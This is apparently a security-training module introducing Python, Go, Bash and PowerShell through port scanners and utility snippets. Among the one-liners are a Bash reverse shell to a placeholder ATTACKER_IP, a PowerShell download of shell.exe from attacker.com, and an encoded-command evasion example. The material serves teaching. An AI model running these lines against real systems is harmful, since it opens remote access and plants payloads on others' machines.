# 03 · Programming Basics for Security

> **Module:** `01-fundamentals/03-programming-basics.md`
> **Series:** Fundamentals → Programming

---

## Why Programmers Make Better Security Professionals

Security practitioners who can read and write code can:
- **Understand** how vulnerabilities are introduced at the source
- **Automate** reconnaissance, scanning, and exploitation tasks
- **Build** custom tools and adapt existing exploits
- **Analyse** malware samples and reverse-engineer binaries
- **Write** secure code and conduct code reviews

---

## Python — The Security Swiss Army Knife

Python is the dominant language in offensive and defensive security scripting due to its clean syntax, rich libraries, and cross-platform support.

### Core Concepts

```python
# Variables and data types
username = "admin"          # str
port = 8080                  # int
is_vulnerable = True         # bool
ip_list = ["10.0.0.1", "10.0.0.2"]  # list

# Control flow
if port == 80 or port == 443:
    print("HTTP/HTTPS detected")
elif port == 22:
    print("SSH detected")
else:
    print(f"Unknown service on port {port}")

# Functions
def check_port(host, port):
    """Returns True if port is open."""
    import socket
    try:
        with socket.create_connection((host, port), timeout=1):
            return True
    except (socket.timeout, ConnectionRefusedError):
        return False

# File I/O — reading a wordlist
with open("rockyou.txt", "r", encoding="latin-1") as f:
    for password in f:
        password = password.strip()
        # attempt login...
```

### Security-Relevant Python Libraries

| Library | Use Case |
|---------|---------|
| `socket` | Raw network connections, port scanning |
| `requests` | HTTP requests, web scraping, API testing |
| `scapy` | Packet crafting and sniffing |
| `paramiko` | SSH automation |
| `hashlib` | Hash computation (MD5, SHA-256) |
| `cryptography` | Encryption and decryption operations |
| `re` | Regex for log parsing and input validation |
| `subprocess` | Running OS commands from Python |

---

## Go — Modern Security Tooling

Go has become the language of choice for building **fast, compiled, cross-platform security tools** (e.g., `gobuster`, `nuclei`, `ffuf`).

### Key Advantages

- Compiles to a single static binary (easy deployment on targets)
- Built-in concurrency (`goroutines`) — fast parallel scanning
- Strong standard library for networking

```go
package main

import (
    "fmt"
    "net"
    "time"
)

func scanPort(host string, port int) bool {
    addr := fmt.Sprintf("%s:%d", host, port)
    conn, err := net.DialTimeout("tcp", addr, 1*time.Second)
    if err != nil {
        return false
    }
    conn.Close()
    return true
}

func main() {
    for port := 1; port <= 1024; port++ {
        if scanPort("192.168.1.1", port) {
            fmt.Printf("[OPEN] Port %d\n", port)
        }
    }
}
```

---

## Bash / Shell Scripting

Bash scripting is essential for Linux-based security work: log parsing, automation, and one-liner attack chains.

```bash
#!/bin/bash
# Simple port scanner using /dev/tcp

TARGET="192.168.1.100"

for port in 21 22 23 25 53 80 443 3306 3389; do
    (echo >/dev/tcp/$TARGET/$port) 2>/dev/null \
        && echo "[OPEN] $port" \
        || echo "[CLOSED] $port"
done
```

### Useful One-Liners

```bash
# Reverse shell (Bash)
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Find SUID binaries (PrivEsc recon)
find / -perm -4000 -type f 2>/dev/null

# Watch log file live for failed logins
tail -f /var/log/auth.log | grep "Failed"

# Base64 encode a payload
echo -n "payload" | base64
```

---

## PowerShell — Windows Automation & Attack Surface

PowerShell is deeply integrated with Windows and is a primary tool for both sysadmins and attackers.

```powershell
# Get all running processes
Get-Process | Sort-Object CPU -Descending

# List open network connections
Get-NetTCPConnection | Where-Object { $_.State -eq "Listen" }

# Invoke a web request (download)
Invoke-WebRequest -Uri "http://attacker.com/shell.exe" -OutFile "C:\Temp\shell.exe"

# Base64 encoded command execution (common evasion)
$cmd = "Get-Process"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$encoded = [Convert]::ToBase64String($bytes)
powershell -EncodedCommand $encoded
```

---

## Code Abstraction Layers

Understanding abstraction helps explain how high-level code becomes machine instructions:

```
Source Code (Python/Go/C)
        ↓ Compiler / Interpreter
Bytecode / Assembly
        ↓ Assembler
Machine Code (Binary / Opcodes)
        ↓
CPU Execution
```

- **Interpreted Languages** (Python, JavaScript): Executed line-by-line at runtime
- **Compiled Languages** (C, Go, Rust): Translated to native machine code before execution
- **JIT-Compiled** (Java, C#): Compiled at runtime for balance of flexibility and speed

---

## 🔗 External References

1. [Python for Hackers – Automate the Boring Stuff](https://automatetheboringstuff.com/)
2. [Go Language Tour (Official)](https://go.dev/tour/)
3. [PayloadsAllTheThings – Shell Cheatsheets](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

*← [02 · Operating Systems](./02-operating-systems.md) | Next: [04 · Computer Networking →](./04-computer-networking.md)*
